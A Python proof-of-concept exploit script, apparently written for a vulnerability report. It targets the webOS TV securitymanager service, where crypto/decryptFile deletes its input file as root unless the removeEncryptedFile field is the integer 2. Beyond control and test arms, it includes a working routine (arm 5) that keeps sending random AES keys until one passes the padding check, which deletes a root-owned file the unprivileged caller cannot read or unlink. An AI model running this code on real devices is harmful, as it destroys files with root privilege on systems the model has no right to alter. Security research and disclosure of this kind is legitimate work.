#!/usr/bin/env python3
"""securitymanager crypto/decryptFile deletes the input file when the caller sends removeEncryptedFile: false.

Run this on the television with /usr/bin/python3.10, as any user. If you
run it as root, every bus call comes from a forked child that first drops
to --uid/--gid (default 505, the uid of the web application runtime).

crypto/decryptFile on com.webos.service.sm decrypts encryptedFilePath with
the caller's AES-256-CBC key and IV, and writes the plaintext to
decryptedFilePath. After a successful decrypt it runs, as root:

    if (removeEncryptedFile == 2 || remove(encryptedFilePath) != -1) ...

So only the integer 2 keeps the input. The boolean false, the boolean true
and an absent field all delete it.

The script makes its own ciphertext (pure-Python AES, no device key) and
sends one decryptFile request per arm. Each arm stages a fresh input file
owned by the caller. The arms differ only in removeEncryptedFile:

  0 control  an ungranted name sends the request. The hub must refuse it,
             so the replies below come from the service, not from an open hub.
  1 keep     removeEncryptedFile: 2      input must stay, output must appear
  2 false    removeEncryptedFile: false  output appears, input is DELETED
  3 absent   no removeEncryptedFile      output appears, input is DELETED

Each arm checks that the output holds the expected plaintext (so the
decrypt succeeded and the deletion is not an error path) and that the
output is owned by uid 0 (so the service that acted runs as root).

PASS means: arm 1 kept its input, arm 2 deleted its input, and both
decrypted.

--verify (run as root) adds arm 4: root stages a valid ciphertext file in
a root-owned 0755 directory. The unprivileged child first tries to unlink
it itself and must get EACCES. It then sends decryptFile with
removeEncryptedFile: false for that path, and the file is gone. This shows
that the deletion runs with root privilege on a path the caller cannot
delete.

Arm 5 (--verify, or --foreign-target PATH from any user) shows that the
input need not be a file the caller encrypted. Its target is a file of
random bytes the caller can neither read nor unlink (with --verify, root
stages 64 bytes from /dev/urandom, mode 0600, in the root-owned directory).
The caller sends decryptFile for that path with removeEncryptedFile: false
and a fresh random key and IV per call, one call per forked child, until the
file is gone or --max-calls is reached. Most keys fail the CBC padding check
(ERR.004, file kept); the first key whose last block unpads deletes the file.

Every file the script creates is under --workdir/poc0063-<nonce>/ and is
removed at the end.
"""

import argparse
import json
import os
import random
import shutil
import struct
import sys
import time

SM = "com.webos.service.sm"
URI = "luna://%s/crypto/decryptFile" % SM
HUB_DENIAL = "Denied method call"
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"

KEY = b"poc0063decryptfilekey0123456789a"   # 32 bytes: the AES-256 key, sent as encKey
IV = b"poc0063decryptiv"                    # 16 bytes: the IV, sent as IV
PLAIN = b"decryptFile ran as root: 0063\n"


# ---------------------------------------------------------------------------
# AES-256-CBC encryption with PKCS#7 padding, standard library only.
# ---------------------------------------------------------------------------
def _sbox():
    sbox = [0] * 256
    p = q = 1
    while True:
        p = p ^ ((p << 1) & 0xFF) ^ (0x1B if p & 0x80 else 0)
        q ^= q << 1
        q ^= q << 2
        q ^= q << 4
        q &= 0xFF
        if q & 0x80:
            q ^= 0x09
        x = q ^ ((q << 1) | (q >> 7)) ^ ((q << 2) | (q >> 6)) ^ ((q << 3) | (q >> 5)) \
            ^ ((q << 4) | (q >> 4))
        sbox[p] = (x ^ 0x63) & 0xFF
        if p == 1:
            break
    sbox[0] = 0x63
    return sbox


SBOX = _sbox()


def _xt(a):
    return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else a << 1


def _expand(key):
    words = [list(key[i:i + 4]) for i in range(0, 32, 4)]
    rcon = 1
    for i in range(8, 60):
        t = list(words[i - 1])
        if i % 8 == 0:
            t = [SBOX[b] for b in t[1:] + t[:1]]
            t[0] ^= rcon
            rcon = _xt(rcon)
        elif i % 8 == 4:
            t = [SBOX[b] for b in t]
        words.append([a ^ b for a, b in zip(words[i - 8], t)])
    return [sum(words[r * 4:r * 4 + 4], []) for r in range(15)]


def _block(rk, s):
    s = [a ^ b for a, b in zip(s, rk[0])]
    for r in range(1, 15):
        s = [SBOX[b] for b in s]
        s = [s[(i + 4 * (i % 4)) % 16] for i in range(16)]          # ShiftRows
        if r != 14:
            out = []
            for c in range(4):
                a = s[4 * c:4 * c + 4]
                t = a[0] ^ a[1] ^ a[2] ^ a[3]
                out += [a[i] ^ t ^ _xt(a[i] ^ a[(i + 1) % 4]) for i in range(4)]
            s = out
        s = [a ^ b for a, b in zip(s, rk[r])]
    return s


def aes256_cbc_encrypt(key, iv, data):
    rk = _expand(key)
    n = 16 - len(data) % 16
    data += bytes([n]) * n
    prev, out = list(iv), b""
    for i in range(0, len(data), 16):
        prev = _block(rk, [a ^ b for a, b in zip(data[i:i + 16], prev)])
        out += bytes(prev)
    return out


# ---------------------------------------------------------------------------
# Minimal luna-service2 client (ctypes only; nothing is installed on the set).
# The hub finds the caller's role from /proc/<pid>/exe. /usr/bin/python3.10
# ships a role of type "regular" with allowedNames "*", so the hub applies
# the normal access-control groups to each call.
# ---------------------------------------------------------------------------
def bus_call(name, uri, payload, timeout=10):
    import ctypes as ct

    ls, gl = ct.CDLL(LS_LIB), ct.CDLL(GLIB_LIB)

    class LSError(ct.Structure):
        _fields_ = [("error_code", ct.c_int), ("message", ct.c_char_p), ("file", ct.c_char_p),
                    ("line", ct.c_int), ("func", ct.c_char_p), ("padding", ct.c_void_p),
                    ("magic", ct.c_ulong)]

    err = LSError()
    ls.LSErrorInit(ct.byref(err))
    handle = ct.c_void_p()
    if not ls.LSRegister(name.encode(), ct.byref(handle), ct.byref(err)):
        return "REGISTER-FAILED: %s" % (err.message or b"").decode("utf-8", "replace")
    gl.g_main_loop_new.restype = ct.c_void_p
    loop = ct.c_void_p(gl.g_main_loop_new(None, 0))
    ls.LSGmainAttach(handle, loop, ct.byref(err))
    ls.LSMessageGetPayload.restype = ct.c_char_p
    replies = []

    def on_reply(_h, msg, _c):
        replies.append((ls.LSMessageGetPayload(msg) or b"").decode("utf-8", "replace"))
        gl.g_main_loop_quit(loop)
        return True

    def on_timeout(_d):
        gl.g_main_loop_quit(loop)
        return 0

    reply_cb = ct.CFUNCTYPE(ct.c_bool, ct.c_void_p, ct.c_void_p, ct.c_void_p)(on_reply)
    timer_cb = ct.CFUNCTYPE(ct.c_int, ct.c_void_p)(on_timeout)
    token = ct.c_ulong(0)
    if not ls.LSCallOneReply(handle, uri.encode(), payload.encode(), reply_cb, None,
                             ct.byref(token), ct.byref(err)):
        return "CALL-FAILED: %s" % (err.message or b"").decode("utf-8", "replace")
    gl.g_timeout_add_seconds(int(timeout), timer_cb, None)
    gl.g_main_loop_run(loop)
    return replies[0] if replies else None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child (dropped to uid/gid if we are root)."""
    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            res = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:
            res = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(res).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def describe(path):
    try:
        st = os.lstat(path)
    except OSError:
        return {"present": False}
    out = {"present": True, "uid": st.st_uid, "mode": oct(st.st_mode & 0o7777), "size": st.st_size}
    try:
        with open(path, "rb") as fh:
            out["matches_plaintext"] = fh.read() == PLAIN
    except OSError as exc:
        out["read"] = exc.strerror
    return out


ABSENT = object()   # arm 3 omits removeEncryptedFile


def body(enc, out, remove):
    b = {"encryptedFilePath": enc, "decryptedFilePath": out, "encKey": KEY.decode(),
         "IV": IV.decode(), "encSize": len(aes256_cbc_encrypt(KEY, IV, PLAIN))}
    if remove is not ABSENT:
        b["removeEncryptedFile"] = remove
    return b


def arm(name, scratch, tag, remove):
    """In the dropped child: stage a caller-owned input, call, read the result."""
    enc = os.path.join(scratch, "in-" + tag)
    out = os.path.join(scratch, "out-" + tag)
    with open(enc, "wb") as fh:
        fh.write(aes256_cbc_encrypt(KEY, IV, PLAIN))
    req = body(enc, out, remove)
    before = describe(enc)
    reply = bus_call(name, URI, json.dumps(req))
    time.sleep(0.5)
    return {"request": req, "reply": reply, "input_before": before,
            "input_after": describe(enc), "output": describe(out)}


def _rand(n):
    alnum = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    return "".join(random.choice(alnum) for _ in range(n))


def foreign(name, scratch, target, max_calls, uid, gid):
    """Arm 5: delete a file the caller did not write and cannot read."""
    def probe():
        out = {}
        try:
            with open(target, "rb") as fh:
                fh.read(1)
            out["own_read"] = "read by the caller (control failed)"
        except OSError as exc:
            out["own_read"] = exc.strerror
        try:
            os.unlink(target)
            out["own_unlink"] = "unlinked by the caller (control failed)"
        except OSError as exc:
            out["own_unlink"] = exc.strerror
        return out
    p = run_as(uid, gid, probe)
    r = p.get("result") or {}
    print("5 foreign target %s %s" % (target, json.dumps(describe(target))))
    print("          caller uid=%s CapEff=%s own read: %s; own unlink: %s" % (
        p.get("uid"), p.get("capeff"), r.get("own_read", p.get("error")), r.get("own_unlink")))
    if "control failed" in json.dumps(r) or not os.path.exists(target):
        print("          INCONCLUSIVE: the caller could read or unlink the target itself")
        return None
    out = os.path.join(scratch, "out-foreign")
    tally, calls = {}, 0
    while calls < max_calls and os.path.exists(target):
        calls += 1
        req = {"encryptedFilePath": target, "decryptedFilePath": out, "encKey": _rand(32),
               "IV": _rand(16), "encSize": 64, "removeEncryptedFile": False}
        res = run_as(uid, gid, lambda q=req, c=calls: bus_call("%sf%d" % (name, c), URI, json.dumps(q)))
        rep = compact(res.get("result") or res.get("error") or "None")
        tally[rep] = tally.get(rep, 0) + 1
        if HUB_DENIAL in rep:
            break
    gone = not os.path.exists(target)
    for rep, n in sorted(tally.items(), key=lambda kv: -kv[1]):
        print("          %5d x %s" % (n, oneline(rep)))
    print("          target  : %s after %d call(s)" % (json.dumps(describe(target)), calls))
    return gone, calls


def unit_state():
    import subprocess
    try:
        return subprocess.run(["systemctl", "show", "-p", "MainPID", "-p", "NRestarts",
                               "-p", "ActiveState", "securitymanager"], capture_output=True,
                              text=True, timeout=10).stdout.replace("\n", " ").strip()
    except (OSError, subprocess.SubprocessError) as exc:
        return "systemctl: %s" % exc


def compact(text):
    return "".join((text or "(no reply)").split())


def oneline(text):
    return " ".join((text or "(no reply)").split())


def show(label, name, res):
    print("%s  name=%s uid=%s CapEff=%s" % (label, name, res.get("uid"), res.get("capeff")))
    r = res.get("result")
    if r is None:
        print("     ERROR: %s" % res.get("error"))
        return None
    print("     request : %s" % json.dumps(r["request"], separators=(",", ":")))
    print("     reply   : %s" % oneline(r["reply"]))
    print("     input   : before %s" % json.dumps(r["input_before"]))
    print("               after  %s" % json.dumps(r["input_after"]))
    print("     output  : %s" % json.dumps(r["output"]))
    return r


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.rm.client.poc" + nonce,
                    help="service name that holds the group decryptFile requires "
                         "(default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--workdir", default="/tmp", help="parent of the scratch directory")
    ap.add_argument("--uid", type=int, default=505, help="uid for the calls when run as root")
    ap.add_argument("--gid", type=int, default=505, help="gid for the calls when run as root")
    ap.add_argument("--verify", action="store_true",
                    help="as root: add the root-owned target arms (4 and 5) and print the unit state")
    ap.add_argument("--foreign-target", metavar="PATH",
                    help="arm 5 against PATH, a file the caller can neither read nor unlink "
                         "(staged by someone else); deleted if the arm succeeds")
    ap.add_argument("--max-calls", type=int, default=4096,
                    help="arm 5: most decryptFile calls to send (default %(default)s)")
    args = ap.parse_args()

    if args.verify and os.getuid() != 0:
        print("--verify stages a root-owned file and needs root.")
        return 2

    scratch = os.path.join(args.workdir, "poc0063-" + nonce)
    os.mkdir(scratch, 0o755)
    if os.getuid() == 0:
        os.chown(scratch, args.uid, args.gid)
    print("scratch %s   key %s   iv %s" % (scratch, KEY.decode(), IV.decode()))
    print("unit    %s" % unit_state())
    foreign_res = None
    try:
        ctl = run_as(args.uid, args.gid, lambda: arm(args.control_name, scratch, "ctl", 2))
        c = show("0 control", args.control_name, ctl)
        if c is None or HUB_DENIAL not in (c["reply"] or ""):
            print("INCONCLUSIVE: the hub did not refuse the ungranted name.")
            return 2

        rows = {}
        for n, tag, remove in ((1, "keep", 2), (2, "false", False), (3, "absent", ABSENT)):
            res = run_as(args.uid, args.gid, lambda t=tag, v=remove: arm(args.name, scratch, t, v))
            rows[tag] = show("%d %-6s" % (n, tag), args.name, res)

        target_gone = None
        if args.verify:
            rdir = os.path.join(scratch, "rootdir")
            os.mkdir(rdir, 0o755)
            target = os.path.join(rdir, "target")
            with open(target, "wb") as fh:
                fh.write(aes256_cbc_encrypt(KEY, IV, PLAIN))
            print("4 verify  root-owned target %s %s" % (target, json.dumps(describe(target))))

            def attack():
                try:
                    os.unlink(target)
                    own = "unlinked by the caller (control failed)"
                except OSError as exc:
                    own = exc.strerror
                out = os.path.join(scratch, "out-root")
                reply = bus_call(args.name, URI, json.dumps(body(target, out, False)))
                time.sleep(0.5)
                return {"own_unlink": own, "reply": reply, "output": describe(out)}

            res = run_as(args.uid, args.gid, attack)
            r = res.get("result") or {}
            print("          caller uid=%s CapEff=%s own unlink: %s" % (
                res.get("uid"), res.get("capeff"), r.get("own_unlink", res.get("error"))))
            print("          reply   : %s" % oneline(r.get("reply")))
            print("          output  : %s" % json.dumps(r.get("output")))
            print("          target  : %s" % json.dumps(describe(target)))
            target_gone = (r.get("own_unlink") not in (None, "unlinked by the caller (control failed)")
                           and not os.path.exists(target))
            print("unit    %s" % unit_state())

        ftarget = args.foreign_target
        if args.verify and not ftarget:
            ftarget = os.path.join(scratch, "rootdir", "foreign")
            with open("/dev/urandom", "rb") as rnd, open(ftarget, "wb") as fh:
                fh.write(rnd.read(64))
            os.chmod(ftarget, 0o600)
        if ftarget:
            foreign_res = foreign(args.name, scratch, ftarget, args.max_calls, args.uid, args.gid)
            if args.verify:
                print("unit    %s" % unit_state())
    finally:
        shutil.rmtree(scratch, ignore_errors=True)
        print("cleanup removed %s%s" % (scratch, " -- STILL PRESENT" if os.path.exists(scratch) else ""))

    def decrypted(r):
        return bool(r) and '"returnValue":true' in compact(r["reply"]) \
            and r["output"].get("matches_plaintext") is True

    keep, false = rows.get("keep"), rows.get("false")
    if not (decrypted(keep) and decrypted(false)):
        print("INCONCLUSIVE: decryptFile did not decrypt in arms 1 and 2.")
        return 2
    kept = keep["input_after"]["present"]
    deleted = false["input_before"]["present"] and not false["input_after"]["present"]
    print("summary: removeEncryptedFile 2 -> input %s; false -> input %s; absent -> input %s"
          % ("kept" if kept else "DELETED", "DELETED" if deleted else "kept",
             "DELETED" if rows.get("absent") and not rows["absent"]["input_after"]["present"] else "kept"))
    if target_gone is not None:
        print("verify : root-owned target the caller could not unlink is %s"
              % ("DELETED" if target_gone else "still present"))
    if foreign_res is not None:
        print("foreign: a file the caller neither wrote nor could read or unlink is %s"
              % ("DELETED after %d call(s)" % foreign_res[1] if foreign_res[0]
                 else "still present after %d call(s)" % foreign_res[1]))
    as_root = false["output"].get("uid") == 0
    print("output of arm 2 owned by uid %s" % false["output"].get("uid"))
    if kept and deleted and as_root:
        print("PASS: the service decrypted in both arms; removeEncryptedFile false deleted the "
              "input as root, and only the integer 2 kept it.")
        return 0
    print("FAIL: kept(2)=%s deleted(false)=%s output_uid0=%s" % (kept, deleted, as_root))
    return 1


if __name__ == "__main__":
    sys.exit(main())
